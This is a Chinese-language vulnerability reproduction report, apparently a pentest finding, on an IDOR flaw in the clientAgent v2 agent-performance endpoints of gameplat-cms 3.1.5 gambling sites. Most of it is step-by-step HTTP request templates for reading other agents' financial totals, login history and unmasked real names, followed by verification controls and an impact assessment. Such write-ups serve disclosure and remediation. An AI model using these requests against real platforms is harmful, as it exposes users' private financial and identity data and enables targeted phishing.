# clientAgent 代理业绩族按 agentId 跨账号读取（IDOR）

适用：CN7 / gameplat-cms 3.1.5 系博彩平台 H5 会员端，路径前缀 `/api/clientAgent/v2/`。
同族接口：`/api/clientAgent/v2/pc/subGrand`、`pc/subBonus`、`pc/subFinance`、`pc/subBetReport`、`/api/clientAgent/v2/allData`、`/api/clientAgent/v2/subDirectInfo`。

## 前置条件

1. 任意一个可自注册的会员账号（该类站点支持免短信注册），拿到**裸会员 JWT**（Authorization 不加 `Bearer`）。
2. 固定头族：`version: 3.1.5` / `client-type: h5` / `tenant: <tenant>` / `langue: zh-CN`。
3. 直连目标：`curl --noproxy '*'` 或 `requests Session(trust_env=False)`。走本机/平台代理会改写响应，造成假阴性。
4. 目标代理的 agentId：同租户为 9 位自增整数，与 memberId 是**两套 ID 空间**，可由自己的 `agentInfo` 取得后按量级推断。

## 复现步骤

### 0) 取本人 agentId（证明 id 无需特权即可获得）

```
GET /api/clientAgent/v2/agentInfo?referer= HTTP/1.1
Host: <target>
Authorization: <A 的裸会员 JWT>
version: 3.1.5
client-type: h5
tenant: <tenant>
langue: zh-CN
```

期望 `200 / code:0`，`data.agentInfo.id = <A_agentId>`（示例量级 687415471）。

### 1) 自读基线（后续逐字节比对用）

```
GET /api/clientAgent/v2/pc/subGrand?id=<A_agentId>&startDate=&endDate=&current=1&size=20&timeType=1
```

期望 `200 / code:0`，`data` 含 `id / vipLevel / registerTime / lastLoginTime / status / online / loginCount / realName / subBetCommissionAmount / subCommissionAmount / dayRechargeAmount / dayWithdrawAmount / dayValidAmount / dayWinAmount / grandRechargeAmount / grandWithdrawAmount`。
记录响应体字节长度与 **md5**。

### 2) 交叉读（核心判据）

用**互无业务关系**的账号 B 的 JWT，把 `id` 换成 A 的 agentId：

```
GET /api/clientAgent/v2/pc/subGrand?id=<A_agentId>&startDate=&endDate=&current=1&size=20&timeType=1
Authorization: <B 的裸会员 JWT>
```

期望 `200 / code:0`，且**响应体与第 1 步逐字节一致（md5 相同）**。
必须再做反向：A 的 JWT + B 的 agentId，与「B 自读」md5 比对。双向都成立才排除单向数据错配/缓存。

### 3) 同族横向确认（同一 token 换对方 agentId）

```
GET /api/clientAgent/v2/pc/subBonus?timeType=1&id=<other_agentId>&current=1&size=20
GET /api/clientAgent/v2/pc/subFinance?timeType=1&id=<other_agentId>&current=1&size=20
GET /api/clientAgent/v2/pc/subBetReport?id=<other_agentId>&current=1&timeType=1&size=20
GET /api/clientAgent/v2/allData?id=<other_agentId>
GET /api/clientAgent/v2/subDirectInfo?id=<other_agentId>
```

期望全部 `200 / code:0`：`subBonus.otherData{activityBonus,missionBonus,rebateBonus,vipBonus,commissionBonus,yuBonus,lowerNum}`、`subFinance.otherData{firstRechargeAmount,rechargeAmount,withdrawAmount,firstRechargeNum,directRechargeNum,withdrawNum}`、`subBetReport.otherData{directValid,otherValid,totalValid,directWin,otherWin,totalWin,betCount}`。

### 4) 三态对照（区分「参数错」与「无权限」）

| 请求 | 期望 | 含义 |
|---|---|---|
| `id=<不存在值，如 999999999>` | `200 / code:400「参数错误[....]」` | handler 在册，id 存在性可判定 |
| 不带 `Authorization` | `200 / code:401「请求非预期或登录凭证已过期」` | 登录门存在 |
| 他人真实 agentId | `200 / code:0` + 他人数据 | **越权成立** |

### 5) 反面对照（排除全局过滤器故障）

同一 token 打 `/api/user/bill/getRechargerOrderList`（v1/v2/v3）传 `orderNo=<他人单号>`、`account=<他人账号>`、`memberId=<他人>`；`/api/user/info` 传 `memberId/account`；`/api/clientAgent/v2/agentInfo` 传 `referer=<他人 agentId>`。期望全部**只回本人数据** —— 说明缺口是 clientAgent 业绩族自身缺陷，而非常见统一过滤器故障。

## 判据汇总

- **同 token 换 id → 响应体 md5 与对方本人自读一致** = 越权成立（关键判据，字节级比对）。
- 双向交叉（A→B 与 B→A）都成立 = 排除单向数据错配、缓存、脏数据。
- 无效 id `code:400` + 零凭据 `code:401` = handler 真实存在且登录门正常，排除「统一 404/兜底页」误判。

## 常见失败原因

- 头族不全（缺 `tenant` / `version` / `client-type`）→ 401 或 5xx，看起来像「无此接口」。
- `Authorization` 加了 `Bearer` 前缀 → 401。
- 用 `memberId` 当 `id` 传 → `code:400 参数错误`（两套 ID 空间）。
- 经代理转发 → 000 / 短包 / 响应被改写，误判阴性。
- 只读自己 id → 无法区分「有归属校验」与「无归属校验」，必须两个互无关系账号交叉。

## 影响边界

- 已坐实：任意会员可跨账号读取任意代理的业绩与资金聚合（充值/提现/有效投注/输赢/返水/佣金）、注册与最后登录时间、`realName`（服务端未脱敏，仅可逆编码），可支撑定向社工/钓鱼与高价值账号筛选。
- 未坐实：不直接产生资金变动；未验证批量枚举速率限制与全量覆盖。定级 medium，不主张 high。